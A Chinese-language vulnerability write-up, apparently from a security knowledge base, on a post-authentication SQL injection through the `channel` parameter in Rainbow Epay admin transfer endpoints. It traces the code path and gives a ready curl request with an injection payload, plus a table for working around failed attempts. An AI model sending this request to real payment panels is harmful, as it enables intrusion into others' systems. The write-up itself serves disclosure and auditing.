# 易支付后台转账 channel 参数 → Channel::get 单引号拼接 SQL

## 0. 一句话

`admin/ajax_transfer.php`、`admin/transfer_add.php`、`admin/transfer_red.php` 三处把 `$_POST['channel']` **原样**传给 `\lib\Transfer::add()` / `red_add()`；`includes/lib/Transfer.php:66` 用 `if($channelid > 0)` 做"数字"判断，`1' OR '1'='1` 的前缀数字 1 在 PHP 7/8 比较中为真 → 进入 `\lib\Channel::get()`；`includes/lib/Channel.php:8` 把该值单引号拼进 SQL，无 intval、无 PDO 绑定、无 addslashes。

## 1. 前置条件

- 目标为彩虹易支付（epay / maajiko-Epay）系 PHP 面板，后台 `/admin/` 可用。
- **后台管理员会话**（`admin` cookie）+ 后台支付密码（`admin_paypwd`）+ 同域 Referer（`checkRefererHost()` 只比对 `parse_url(Referer)['host']` 与 `HTTP_HOST`）。
- 能读到同版本源码树（本条目为**源码级判读**，不是线上注入实测）。PHP 7/8。
- 通道：`curl -k --noproxy '*'` 直连，串行 ≥2s。

## 2. 调用链（逐行）

```text
admin/ajax_transfer.php:210   $channelid = isset($_POST['channel']) ? $_POST['channel'] : null;
admin/ajax_transfer.php:212   \lib\Transfer::add(0,$type,$out_biz_no,$payee_account,$payee_real_name,
                                                   $money,null,$desc,null,$channelid);
admin/transfer_add.php:26     同上（直接取 $_POST['channel']）
admin/transfer_red.php:23     同上（红包转账分支）

includes/lib/Transfer.php:66  if($channelid > 0){
includes/lib/Transfer.php:67      $channel = \lib\Channel::get($channelid, $userrow['channelinfo']);
includes/lib/Channel.php:8    $value = $DB->getRow("SELECT * FROM pre_channel WHERE id='$id' LIMIT 1");
```

同文件内其它通道取值点写的是 `intval($_POST['channel'])` —— 这是最有力的"非误报"对照：同一个参数在别的分支被强制取整，只有这三处漏了。

## 3. 请求/复现

先按正常后台流程登录并取到 `admin` 会话与 `admin_paypwd`，再发转账请求（字段名按目标版本微调）：

```bash
H='https://<epay-host>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0'
curl -sS -k --noproxy '*' -b admin.jar -A "$UA" \
  -H "Referer: $H/admin/transfer_add.php" -H "Origin: $H" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'channel=1'"'"' OR '"'"'1'"'"'='"'"'1' \
  --data-urlencode 'type=1' --data-urlencode 'out_biz_no=probe001' \
  --data-urlencode 'payee_account=probe@example.com' --data-urlencode 'money=0.01' \
  --data-urlencode 'admin_paypwd=<后台支付密码>' \
  "$H/admin/ajax_transfer.php"
```

对应的 SQL 变成：

```sql
SELECT * FROM pre_channel WHERE id='1' OR '1'='1' LIMIT 1
```

即始终命中 `pre_channel` 第一行（任意通道配置），与传入 id 是否存在无关。

## 4. 判据

1. **静态**：三处调用点均直接取 `$_POST['channel']`，而 `Channel::get` 内是 `id='$id'` 单引号拼接。
2. **静态对照**：同文件其它分支用 `intval($_POST['channel'])`，说明这是遗漏而非设计。
3. **动态（若做线上验证）**：传一个**不存在**的 channel id（如 `999999`）应当报"通道不存在/通道信息不存在"；传 `1' OR '1'='1` 应返回有效通道或转账单落库且 channelid 非 0 —— 两档响应/落库差异即命中。
4. `1' OR '1'='1` 能过 `>0`：PHP 7/8 对 `"1' OR ..."` 做 numeric string 比较，前缀数字 1 > 0 为真。PHP 5 同样成立。

## 5. 影响

- 后台管理员（已过登录 + 支付密码 + Referer 校验）可越权选择/探测通道，进而影响转账落库的通道归属。
- 该点位于单引号字符串上下文，具备 UNION/布尔条件注入的语法空间；但**本条目未做线上注入验证**，不主张可读任意表。定级 medium（post-auth）。

## 6. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 直接 403 / 302 到登录 | 没有 admin 会话，或 `admin_paypwd` 未通过，或被 `checkRefererHost` 拦住（Referer 域必须与 `HTTP_HOST` 完全一致，含 www/端口差异） |
| 传了 payload 但仍报"通道不存在" | 该实例的对应调用点已改为 `intval()`；换 `transfer_add.php` / `transfer_red.php` 另两个入口复测 |
| 报"通道信息不存在"且不落库 | `pre_channel` 表为空，或 payload 未进入 `>0` 分支（检查是否被前置 WAF 截断单引号） |
| 转账成功但 channelid=0 | payload 被转义（`daddslashes` 等）或走了另一条 `intval` 分支；以落库值回读为准 |
| 走代理响应被改写 | 必须 `--noproxy '*'` 直连 |

## 7. 边界

- `/pay/<func>/<trade_no>/` 收银台兜底路由经同版本判读**无同型注入面**，不要混为一谈。
- 本条与 `getshop.php` / `cashier.php` / `submit2.php` 的 trade_no 注入判负（kb#28181）不是同一参数、不是同一文件，结论不可互相套用。